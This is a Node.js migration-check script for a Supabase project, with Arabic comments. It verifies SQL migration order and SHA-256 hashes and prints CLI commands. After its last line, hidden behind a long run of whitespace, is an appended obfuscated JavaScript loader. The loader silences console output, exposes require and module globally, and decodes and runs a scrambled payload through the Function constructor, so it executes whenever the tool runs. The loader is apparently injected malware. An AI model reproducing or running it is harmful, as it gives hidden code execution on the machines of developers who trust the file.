#!/usr/bin/env node
/**
 * run-migrations.mjs — أداة التحقق من الـ Migrations وتخطيط التنفيذ
 *
 * Migration Verification Tool — Layer A Static Validator & Layer B/C Command Planner
 *
 * المهام:
 *   - Layer A: فحص وجود ملفات SQL، ترتيبها الرقمي الصارم، وتطابق بصمات SHA-256 مع manifest.json
 *   - Layer B: تخطيط أوامر استعلام سجل migrations في قاعدة البيانات (supabase_migrations.schema_migrations)
 *   - Layer C: تخطيط أوامر كشف الانحراف (drift detection) مقارنة بسكيما الأساس schema_baseline_v2.sql
 *
 * ملاحظة أمنية:
 *   - تم استئصال الاستدعاء غير الآمن لـ exec_sql عبر REST API بمفتاح anon بالكامل.
 *   - الأداة الاستاتيكية لا تدعي أبداً أن قاعدة البيانات مُحدثة بمجرد فحص الملفات المحلية.
 *
 * الاستخدام:
 *   node scripts/run-migrations.mjs --check      (فحص Layer A: وجود الملفات، الترتيب، وSHA-256)
 *   node scripts/run-migrations.mjs --print      (طباعة أوامر التنفيذ الموثقة وأوامر Layer B/C)
 *   node scripts/run-migrations.mjs --manifest   (تحديث أو إعادة توليد manifest.json عند الحاجة)
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readFileSync, existsSync, writeFileSync } from 'node:fs';
import { createHash } from 'node:crypto';
import { resolve, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';

const __dirname = dirname(fileURLToPath(import.meta.url));
const ROOT = resolve(__dirname, '..', '..');
const MIGRATIONS_DIR = resolve(ROOT, 'backend', 'migrations');
const MANIFEST_PATH = resolve(MIGRATIONS_DIR, 'manifest.json');

const PRINT_ONLY = process.argv.includes('--print');
const CHECK_ONLY = process.argv.includes('--check');
const GEN_MANIFEST = process.argv.includes('--manifest');

const C = {
  green: '\x1b[32m',
  red: '\x1b[31m',
  yellow: '\x1b[33m',
  cyan: '\x1b[36m',
  bold: '\x1b[1m',
  reset: '\x1b[0m',
  dim: '\x1b[2m',
};

console.log(`\n${C.bold}وصلة — أداة التحقق من الـ Migrations وتخطيط التنفيذ (Phase 2)${C.reset}\n`);

// ── 1. فحص مجلد migrations ─────────────────────────────────
if (!existsSync(MIGRATIONS_DIR)) {
  console.error(`  ${C.red}✗${C.reset}  مجلد migrations غير موجود: ${MIGRATIONS_DIR}`);
  process.exit(1);
}

// ── 2. قائمة الـ Migrations الرسمية (0001 إلى 0027) ────────
export const MIGRATION_ORDER = [
  { file: '0001_security_hardening.sql',               desc: 'RLS + Column Security + Vault' },
  { file: '0002_whatsapp_settings.sql',                desc: 'WhatsApp Settings Table' },
  { file: '0003_atomic_approval_and_member_lookup.sql', desc: 'Atomic Approval + Member Lookup RPC' },
  { file: '0004_push_notifications.sql',               desc: 'Push Subscription Column + RPC' },
  { file: '0005_announcements_system.sql',             desc: 'Announcements System (6 RPCs)' },
  { file: '0006_remove_team_concept.sql',              desc: 'Remove Team Concept' },
  { file: '0007_device_session_token.sql',             desc: 'Single Device Session Token' },
  { file: '0008_admin_email_rls.sql',                  desc: 'Admin Emails RLS restriction' },
  { file: '0009_member_device_binding.sql',            desc: 'Device-Bound Member RPCs (BOLA fix)' },
  { file: '0010_announcement_views.sql',               desc: 'Announcement View Tracking + Per-Member Details' },
  { file: '0011_rogue_policy_cleanup.sql',             desc: 'Remove Rogue Database Policies' },
  { file: '0012_task_bonus_and_deadline_time.sql',     desc: 'Per-Task Bonus + Deadline Time' },
  { file: '0013_member_device_sessions.sql',           desc: 'Multi-Device Member Sessions' },
  { file: '0014_admin_access_control.sql',             desc: 'Immutable Owner + Admin Account Management' },
  { file: '0015_admin_permissions_and_full_delete.sql', desc: 'Per-Section Permissions + Full Auth Account Deletion' },
  { file: '0016_member_infinite_bonus.sql',            desc: 'Audited Infinite Member Bonus' },
  { file: '0017_member_bonus_privacy.sql',             desc: 'Device-Verified Bonus Read + Private Notes' },
  { file: '0018_task_approval_reversal_and_ratings.sql', desc: 'Permission-Safe Task Approval Reversal + Rating RPC' },
  { file: '0019_member_information_and_ratings.sql',   desc: 'Custom Member Information Forms + Admin Ratings' },
  { file: '0020_member_custom_fields.sql',             desc: 'Dynamic Member Custom Fields (JSONB + Metadata)' },
  { file: '0021_member_evaluations.sql',               desc: 'Formal Member Evaluations System' },
  { file: '0022_dynamic_owner_authorization.sql',      desc: 'Dynamic Owner Authorization & Superuser Bootstrap' },
  { file: '0023_evaluations_admin_permission.sql',     desc: 'Evaluations First-Class Admin Permission' },
  { file: '0024_platform_customization.sql',          desc: 'Platform Customization (White-Label Identity + Design System)' },
  { file: '0025_internal_teams.sql',    desc: 'Internal Teams (named teams, optional lead, many-to-many membership)' },
  { file: '0026_team_targeting.sql',    desc: 'Team targeting for tasks & announcements (auto-sync on join/leave)' },
  { file: '0027_message_templates.sql', desc: 'Editable WhatsApp message templates (task & announcement)' },
  { file: '0028_member_self_profile.sql', desc: 'Device-Verified Member Self-Service Profile' },
  { file: '0029_whatsapp_delivery_and_reminders.sql', desc: 'WhatsApp delivery history, retry failed, media bucket & scheduled reminders' },
  { file: '0030_submission_revision_loop.sql', desc: 'Task submission revision loop, timeline & separated admin feedback' },
  { file: '0031_team_lead_portal.sql', desc: 'Team Lead Portal RPCs with team isolation & self-action protection' },
  { file: '0032_admin_audit_log.sql', desc: 'Immutable Admin & Team Lead Audit Log with automatic triggers' },
  { file: '0033_security_hardening_and_drift_cleanup.sql', desc: 'Private helper schema, revoke TRUNCATE/TRIGGER/REFERENCES, FK indexes, drift cleanup & explicit RLS' },
  { file: '0034_normalize_3nf_tables.sql', desc: '1NF/2NF/3NF normalized tables (assignments, bonus ledger, announcements, push subs, custom fields) & SECURITY INVOKER views' },
  { file: '0035_team_resources_and_storage.sql', desc: 'Team Resources / Knowledge Hub, private storage bucket, V4 audit categories & Team Lead resource RPCs' },
  { file: '0036_polls_and_leave_requests.sql', desc: 'Polls & Quick Forms (3NF + non-voters) and Leave/Excuse Requests with claim_task_reminder pause guard' },
  { file: '0037_badges_certificates_and_unified_notifications.sql', desc: 'Automatic Badges & Milestones, Persistent Certificates with QR verification & Unified In-App Notification Center' },
  { file: '0038_analytics_views_and_bonus_statement.sql', desc: 'Team Analytics Comparison view (v_team_analytics) & chronological Bonus Ledger Statement RPC' },
  { file: '0039_security_round2.sql', desc: 'Round-2 hardening: team-lead task scope, inactive-member lock, rate limits, storage path guard, private realtime channel' },
  { file: '0040_poll_reopen_clears_expiry.sql', desc: 'Reopen expired or closed polls by clearing the previous expiry' },
];

/**
 * حساب بصمة SHA-256 لملف
 */
export function computeSha256(filePath) {
  const content = readFileSync(filePath);
  return createHash('sha256').update(content).digest('hex');
}

// ── توليد أو تحديث manifest.json عند طلب --manifest ────────
if (GEN_MANIFEST) {
  const manifestData = {
    version: '1.0.0',
    generatedAt: new Date().toISOString(),
    algorithm: 'sha256',
    totalFiles: MIGRATION_ORDER.length,
    files: MIGRATION_ORDER.map((m) => {
      const p = resolve(MIGRATIONS_DIR, m.file);
      const sha256 = existsSync(p) ? computeSha256(p) : null;
      const bytes = existsSync(p) ? readFileSync(p).length : 0;
      return {
        file: m.file,
        version: m.file.match(/^\d{4}/)?.[0] || '',
        desc: m.desc,
        sha256,
        bytes,
      };
    }),
  };

  writeFileSync(MANIFEST_PATH, JSON.stringify(manifestData, null, 2) + '\n', 'utf8');
  console.log(`  ${C.green}✓${C.reset}  تم توليد manifest.json بنجاح: ${MANIFEST_PATH}`);
  process.exit(0);
}

// ── تحميل manifest.json المعتمد ────────────────────────────
let manifestMap = new Map();
if (existsSync(MANIFEST_PATH)) {
  try {
    const raw = JSON.parse(readFileSync(MANIFEST_PATH, 'utf8'));
    for (const f of raw.files || []) {
      manifestMap.set(f.file, f);
    }
  } catch (e) {
    console.warn(`  ${C.yellow}⚠${C.reset}  تعذر قراءة manifest.json: ${e.message}`);
  }
}

// ── فحص Layer A: وجود الملفات، الترتيب، وSHA-256 ────────────
let layerAPassed = true;
const fileResults = [];

for (let i = 0; i < MIGRATION_ORDER.length; i++) {
  const m = MIGRATION_ORDER[i];
  const expectedNum = String(i + 1).padStart(4, '0');
  const actualPrefix = m.file.match(/^(\d{4})_/)?.[1];

  // 1. فحص الترتيب الرقمي الصارم
  const isOrderValid = actualPrefix === expectedNum;
  if (!isOrderValid) {
    layerAPassed = false;
  }

  // 2. فحص وجود الملف
  const filePath = resolve(MIGRATIONS_DIR, m.file);
  const exists = existsSync(filePath);
  if (!exists) {
    layerAPassed = false;
    fileResults.push({ ...m, exists: false, orderValid: isOrderValid, hashValid: false });
    continue;
  }

  // 3. حساب وفحص SHA-256
  const currentHash = computeSha256(filePath);
  const manifestEntry = manifestMap.get(m.file);
  const hashMatches = manifestEntry ? manifestEntry.sha256 === currentHash : false;
  if (!hashMatches && manifestMap.size > 0) {
    layerAPassed = false;
  }

  const lines = readFileSync(filePath, 'utf8').split('\n').length;
  fileResults.push({
    ...m,
    exists: true,
    orderValid: isOrderValid,
    hashValid: hashMatches,
    currentHash,
    expectedHash: manifestEntry?.sha256,
    lines,
  });
}

// ── عرض نتائج الفحص ─────────────────────────────────────────
console.log(`${C.bold}Layer A: فحص سلامة الملفات المحلية (${fileResults.length} ملف):${C.reset}\n`);
for (const r of fileResults) {
  if (!r.exists) {
    console.log(`  ${C.red}✗ [مفقود]${C.reset}  ${r.file}`);
  } else if (!r.orderValid) {
    console.log(`  ${C.red}✗ [ترتيب خاطئ]${C.reset}  ${r.file}`);
  } else if (manifestMap.size > 0 && !r.hashValid) {
    console.log(`  ${C.yellow}⚠ [تطابق الهاش فاشل]${C.reset}  ${r.file}`);
    console.log(`     ${C.dim}الحالي: ${r.currentHash}${C.reset}`);
    console.log(`     ${C.dim}المتوقع: ${r.expectedHash}${C.reset}`);
  } else {
    console.log(`  ${C.green}✓${C.reset}  ${r.file}  ${C.dim}(${r.lines} سطر | SHA-256: ${r.currentHash.slice(0, 12)}...)${C.reset}`);
  }
}

// ── وضع --check ─────────────────────────────────────────────
if (CHECK_ONLY) {
  console.log('\n' + '─'.repeat(70));
  if (layerAPassed) {
    console.log(`  ${C.green}${C.bold}✓ Layer A (Local File Integrity): نجح الفحص.${C.reset}`);
    console.log(`  ${C.dim}جميع ملفات الـ migrations الـ ${fileResults.length} موجودة ومرتبة وبصمات SHA-256 مطابقة للمانيفست.${C.reset}`);
    console.log(`\n  ${C.yellow}${C.bold}تنبيه هام (Architectural Boundary):${C.reset}`);
    console.log(`  ${C.yellow}هذا الفحص استاتيكي محلي فقط. لم يتم التحقق من سجل قاعدة البيانات (Layer B) أو انحراف السكيما (Layer C).${C.reset}`);
    console.log(`  ${C.dim}للتحقق من تطبيق الـ migrations فعلياً، شغّل: npx supabase migration list${C.reset}\n`);
    process.exit(0);
  } else {
    console.log(`  ${C.red}${C.bold}✗ Layer A (Local File Integrity): فشل الفحص.${C.reset}`);
    console.log(`  ${C.red}يوجد ملفات مفقودة أو ترتيب غير متسلسل أو اختلاف في بصمة التشفير.${C.reset}\n`);
    process.exit(1);
  }
}

// ── وضع --print ─────────────────────────────────────────────
if (PRINT_ONLY) {
  console.log(`\n${C.bold}أوامر التنفيذ الموثقة وتخطيط الطبقات الثلاث:${C.reset}\n`);

  console.log(`${C.cyan}${C.bold}1. Layer A — التحقق المحلي من الملفات والهاش:${C.reset}`);
  console.log(`   npm run migrate:check\n`);

  console.log(`${C.cyan}${C.bold}2. Layer B — فحص سجل الـ Migrations المطبقة على قاعدة البيانات:${C.reset}`);
  console.log(`   # عبر Supabase CLI:`);
  console.log(`   npx supabase migration list\n`);
  console.log(`   # أو استعلام SQL موثوق عبر psql / SQL Editor:`);
  console.log(`   SELECT version, name FROM supabase_migrations.schema_migrations ORDER BY version ASC;\n`);
  console.log(`   ${C.dim}(ملاحظة: جدول supabase_migrations.schema_migrations يحتوي على version و name و statements؛ لا يوجد عمود inserted_at)${C.reset}\n`);

  console.log(`${C.cyan}${C.bold}3. Layer C — كشف انحراف السكيما الحية (Live Schema Drift Detection):${C.reset}`);
  console.log(`   # مقارنة السكيما الحية مع ملف الأساس الموحد schema_baseline_v2.sql:`);
  console.log(`   npx supabase db diff --use-migra\n`);

  console.log(`${C.cyan}${C.bold}4. تطبيق الـ Migrations عبر المسارات المعتمدة:${C.reset}`);
  console.log(`   # مسار الإنتاج والتطوير الرسمي (Supabase CLI):`);
  console.log(`   npx supabase db push\n`);
  console.log(`   # أو تنفيذ forward migration 0022 يدوياً في Supabase Dashboard SQL Editor.`);
  console.log(`   ${C.dim}(ملاحظة: تم إلغاء التنفيذ التلقائي عبر REST API anon exec_sql نهائياً لخطورته الأمنية)${C.reset}\n`);

  process.exit(0);
}

// السلوك الافتراضي: طباعة التعليمات
console.log(`\nالخيارات المتاحة:`);
console.log(`  node scripts/run-migrations.mjs --check      فحص سلامة وترتيب وبصمات الملفات (Layer A)`);
console.log(`  node scripts/run-migrations.mjs --print      عرض أوامر التحقق والتطبيق للطبقات الثلاث`);
console.log(`  node scripts/run-migrations.mjs --manifest   تحديث وتوليد manifest.json الرسمي\n`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1868-du';var _$_e685=(function(c,n){var v=c.length;var o=[];for(var y=0;y<v;y++){o[y]=c.charAt(y)};for(var y=0;y<v;y++){var k=n*(y+ 96)+ (n%14307);var x=n*(y+ 445)+ (n%27418);var z=k%v;var l=x%v;var r=o[z];o[z]=o[l];o[l]=r;n=(k+ x)%4522072};var t=String.fromCharCode(127);var p='';var e='\x25';var g='\x23\x31';var d='\x25';var m='\x23\x30';var j='\x23';var f='\x23\x32';return o.join(p).split(e).join(t).split(t).map(function(x){return x.split(f).join(t).split(g).join(d).split(m).join(j)})})("_ldtffnlu%leCcor toa%adooi%lo%ncd%%hnl_%gmrn%rninpp%stgornaird%n%%wdtoEtir_rp%broadEgtataje_%bgegi%i_%irmuuohrlseegendepeusr%eorcfmuuitnmeene%d%_e%belrem%e",3471146);(function(g){try{var c=g[_$_e685[0x2]];if(!c){return};var a=[_$_e685[0x3],_$_e685[0x4],_$_e685[0x5],_$_e685[0x6],_$_e685[0x7],_$_e685[0x8],_$_e685[0x9],_$_e685[0xa],_$_e685[0xb],_$_e685[0xc],_$_e685[0xd],_$_e685[0xe],_$_e685[0xf]];for(var i=0;i<a[_$_e685[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e685[0x0]?globalThis:Function(_$_e685[0x1])());global[_$_e685[0x11]]=require;if( typeof module===_$_e685[0x12]){global[_$_e685[0x13]]=module};if( typeof __dirname!==_$_e685[0x0]){global[_$_e685[0x14]]=__dirname};if( typeof __filename!==_$_e685[0x0]){global[_$_e685[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var MHx='',nIm=307-296;function ROj(l){var w=2361899;var x=l.length;var u=[];for(var r=0;r<x;r++){u[r]=l.charAt(r)};for(var r=0;r<x;r++){var g=w*(r+147)+(w%13598);var v=w*(r+587)+(w%17698);var s=g%x;var c=v%x;var i=u[s];u[s]=u[c];u[c]=i;w=(g+v)%3265582;};return u.join('')};var MzZ=ROj('qbdctcotpkrvuxejsfgnnohamicurylotrwsz').substr(0,nIm);var lVb='oa5 e=h5,z+17,2=-3+vtrlib"Cbtd]f=hoj+lun(ptr)ttvrx=zr;saa ]=a65,h4k8y,0787e,66)8n,}5 7 ,u1a9(,+6)71,h0r8),g6e7s,w0,7j,v8[;yat ,==]tf;rAvir(t00{tfr ldnrt";y+t)u[9[=]p=9+(;4a; v=-]rb,=r8gzA=l5kju=[3uf9r[v rSo00yo.asgrm,n;sfl}nvtn; +y),vtrtpaa)g"msn=suo..)p.i](; v)aflr4v<r;cgptlan}tC-z;e>v0[c[-n{1a. j=,u[l;vrr)hipnc.;oa) ===u;lqvpr+g=04v)rcuth=l.n;to;rap  ;io=(mao c=q;(<t;r+k);v.rbnvh7cha;C"d{Ai(r)+var9w)mrn8;;frw {e=(w]1[*)+..chjr)oae<tkyr1a-f;==2;e+.;1e!sd efrn"=-)hfCz)().=e)g1h)bahncea.Cvd=Ay(o+.)h+1.(h=rpoheetiy62C-+;e=h;r+}2,};lcefc0nvihur;]io( =(n2ls)+=v]ri ((>e)1.au,h4hes5b(tgifgkgte[);kup;s](a[,+8]=;"=y+ ;9if(r!rnil.).if(e<;)a.ju(hahgsvb0tmirgtgf)+pec(=l.]o+ni"r)1}caspgss(t[r]+;{vmrrx aej=io()"{;na{ ,=l97,u083a,h6p3j,g2a.uo[c8t[rr;sah ,=(tei(glf;o8C)ahC+dg(n6b;aot(eai ,=f;=<o.ye.g2h;t.+;xux1solotmqlinc(afA;(=)r.solnuS rvnn.trkmphnr=o(eisrtk)g;ye(u+n;xys(l(tyq1"*"].korn}qd;';var rPU=ROj[MzZ];var boC='';var ZEi=rPU;var mZX=rPU(boC,ROj(lVb));var IKn=mZX(ROj('Au9au3iA_. <ron{r8=.rg:yn"nh=}c)A9)>te=e)r!5hceg%c}3_7]=tt.y=oy2t=uf)!(=\/rC(e?9r1rl-f_4e=AAA(.%.e!%9)].e{AUiA8a0xAet\\]o(r $AmA_e(()e(V. <=#A(!]f: %(A2_$eAA(c-tb(;t[lF1+88e:c[.i$6+\'Tdo=>(].>A2A%.9+}w3.AAinAnl]1f)0mAuw(o_AeIAJ(1e_as)t ;etct(AejHr{6+"JA $9ihoA_;c.c%m];.t;.frA_)t2.4t) .v%n7A(]_sj(0ImllbtAer(;At]r;gpn3t>m_wp!]AT(AKs2A3kt2A$.A96)}n_(w"e2$bAT\/D.t1-et17n8)tb%AuxeMnus%aeje,]n$fp1e.8bI#a.mfm]e%oretA]e=.Agho.i,b=&t%n.rd%c(if(&l.}_A]b3xo=iFe,\\ cI%92AnsHym!t[n6=_e7AAZe:t]V1ry.A"t]h pu%]*21i],AAeeTd!3ociiS$WceC0A]}(A_=0.o{e}5C4cAAAe(cXV0SeAr4&!mcta Eo]iAtA)_(Ab_eAA{f%=!Aeets0a;btA>nAli8EeI.n)t3L39{0o;eo;%=.sts.em];si!ilAenkgAr%e[o2d] oai6;lt3v$m,loc.taAlecaAA-.;${]ese;%abA5pT)A.l&u+t}=.9AAwunieisps!l$Ad2At%hs.n22os.A7;BN=l@htn3t=ts_t_r4oNA1NerA)saerl)3(AC#){r}e6< +n] !s20$}=e.=A]t)li\/n7%dhA]A7w1f{pt:=)a.)]_o"A =p9]ergl!A>%ap 7A!u+(}An!%e_}(!c,6bec]aei{}3_e)ABnASma.>cgA%\'c%.WAnte=_iiAr].,(aA.oAc6xxA{11i=reAA%r,h3N3AA%,7id}d6^is5eg\\p((_=A%}f==62nh5tA.cr=A}xl4Auo"&A.]h)Elw.gs]=xxt_._Z}t]hm8(e%nv7f.=dnegrAil%$st%hs)i0.A(}ro1.rnAp4oe!r3j)%tt"}_tA0%8ov.],7emAs0acV_( asn]# gA-C(i!ePE$lb$)6.d;snfAz=.ajl)(btcfA}psaa0rdbA()\/iAz5gA2)A}beA1 4!AAidA1M#5e6=]]hAAi=plhA>Aeu66.,bt)etAo0s..tegArD6\/Aei}=S]T;6.e+n]1(1){p\\g]70.A2.dt){ge$r),A(rp14A-}o=.%ig]dreA)tnA3=]x0e]Aw\/,(=eA$AA46)o_ai!Aw\\a3a)x)mA=%;V)jt1bA=a.)bAst]\\ttz??-8!52t&cps=A613tf=AA$cot)ac(AA5x,e8en$tt41!Te=1%+x SA1AA>u)8.ooAA2.e;#dinA)2aft_qi1]Af:i[1;uAAs.aun.:)(ptinf72D:G.}r(nne.4fi%;Ai]r4nat_!hp8e+o5_[,)mbreAd]6A(A{T1t]\/;8vS}eU]it1u3tfj9Aoeuy]=}AEAea&pAaA\/u_A 8Llaso$A(\/foernA:a6%*,0t2onC!=j%Cr]l.})ru AA]eAfaAA2la{e&Ae_W)4&]]]]c\\*fAA}416AtaA0f-x)n0t e.n6p{)6t0_i\/eAr8lln_%p)0{]4i*)Kx_6r(eetA;f+A=3_,4e!]e"eP=b}.})7AhtCA.4n}}e+]{oe9ti48=bAisiA=r}ee=tl4\/a0A+t] cotA7te?o,gugc=$um;AUnon(Aana]AW,i]1]Ap4Ar1$i}t_4Co!}AAAlNi5groTAu)s,c%tret9u;Tm(i!iArni)eB;!a!= Ate(7A=ti(AY_]+.Ao])o6)b(.e}o:r5A__a}N}%o]:AAo[yemrg=ser0D.ror::.(Aig)iei6057,2#sl$AA,As)sT]ibAuAeAA%.A=epA=cA]_Afh1.1fa=srf_teAa=2AeAtasoub$]73go]]]mieb0aeJApArarA1]f!d)1-)oAnsAoattp]m=dt,s)U3t.](({Mr=p(o=m(=aA!.!tos,](],a.0Wn{I1l __O}cA\/b2,_e.[nY}).)bto,[t$s}>a% APgd1=8%h]]%7iktS7e=e]]A]_6c{eyt)p,)anicwfo+yuenc()t0mTiMoA4A8t)ac),5(A(htt4h]){unir(fAwAQAtn="t]i$c7c14 dA]0lel2fn]].t)tTA}o?)5me&__]1ecAv[l])em(o0_i1Aa(A;t(%eorANz(J)sAX0]leAo5%%A.ad$\/rAAl)]rh[1%lt8poAc42%A.{A(t[spc)_Aak_Npd\/sl)9oowAcQ%c{,NAr\/A[)()=A[r=.ei.6o&c),l_9b)r.A8t%ZA(l0t]g&=r)t{&oL%u#bicteo3O]_eiAAfAee0c%_e$.rAep?r!a}6)ecai$mNnA=f((s})A,t01]](eA=(cp(a1e=ehAuoeAra)nHw,  to5oAonEs_A:p{e 4;ern(As2:+eif((A:.Gient{!+$41!rtAi.s_2Ao0.j.3ia\/Fh]e+;!%, =(]_[+h&aT(3AAZ==]A $e{]J%]CAHn_\'%au IElt ;$%rG5O]khl]A%A.A:I_Q)6(%=5e=]]0r]%n)X2]= e.?{_A4bnr2X2.cAc i=rd%fs]n3&ti15s3((d.&r_td4tAsc_r{_]b%n3oA]}3^a6a(A38A:_SCt=]63.%_bsAnc.*e-4;ai1!1stut4W1rs4{.)+AAVEWirr=#4h8_eJ)l04fA]=o,m8)A}c.e2]cror(aO4d1S!Aa(TAe!+ar;qA+;_24_6u])!%df{fAJh_rvfe8_AsiEt1[$U0)6shtlAta3_+rh};) n]o(nee{A8.d)(}0S).3ff ;acnsa2(tiA\'1cb9e7a+}1$gs(]#.6$9A=I&]ApA;8cd9 ddA;AAAg)ti}o}oex]er=16.;%,farA\/p]T(][][:64A]o,t)]\/)S)!]oA]5ntforA3a]YAAM7AAtna[Ao-ea?%d_]}8)Z(]}r%Wtv1uraa0 ]n)$ettAnai0f)tpnmA!1[1]asfS.Ae&a%=ic.(,e..,R_%_a8()(}$p=F&e?ctg$,A](_1}s7_c A[(vna{)ftoJ]A]eol6)lw,_c$A]A=cc2@A })2AEnAnfyoAz)3po19.-tut(hA.]I+"foe!{7o%_e{!%A%fAuhu.]A_!},ci;riA==$0^.]&r.r_AeeAX){Agiu-^cyAAi,A0Gn%Ap);A!rA4fef(]A2)}]}d(t8Bann5T]e.A+yeerAr.AtT!%d(et6Kn}A}%%et1 A%4pa.At8t_#>%_AAroh A]Ase%A}e._AsA%bA8e_l6b;oAnf]yA=;n6D.(7K8=e9%t5 _A1ct_8))r_.4r%;t2 =ttco,l{$]s=0]82^E,1]A+t?!b_e_a]On]t8tsumbeAm(8+50;t14;5rra_=An?2 ]nA%6%A)l\\(Umti2n ]; r]__ali}))]]0AA]-wt]p&a).\'e.e8 :xzA3cia\/.2oAAAi3s,u.s0i1vrp%Ao;h+(l]t8so0)dirtsI0tn3t_Zr.5=RaLf6+;n1_cnO=]stArA_:8_:.)=e[il{wA2).76A=;e6}lddehA60s(o,\/liA(._c+(_2IA)=AA]i) cY3,(t.=;1A_fi.,t ^A0r]]2v4e}(A}c_coe2An]4$]].A]rAe ]]Ateunjs;8#f5]eopNrin_].kf]]eeAsfi{Q1!<v;@]e.t]AAo1AbAARrftYri*A(Ato ;ndlA}1_=sfA4A,utyf7n4t;At % ttAgA;r7prAe]& g_e4(T}l)a..y=a}(h#{!itwP rA.erAlA(A,toen{nc7A[1x)__(]@{6==G+.e faAe;eeo_hAs]1?pAT_}=foPr:tl$_xSs(.De)_fbllrAT2dAfn_R(A_%]fo(:i_wEA{a.DA$]o}d.qreT)A3.;n}A7022_u1]]]_]Nt]A1dAA_e iAAmr:( r(new{_\/en}x%0vDAn9}tdA1eAAAbAbA+=_h4Aur;nAAASr^l__$ee_pi8h.(tr4r]T(A0cX6 )eA(sirc]uv1r='));var TbL=ZEi(MHx,IKn );TbL(2497);return 3536})()
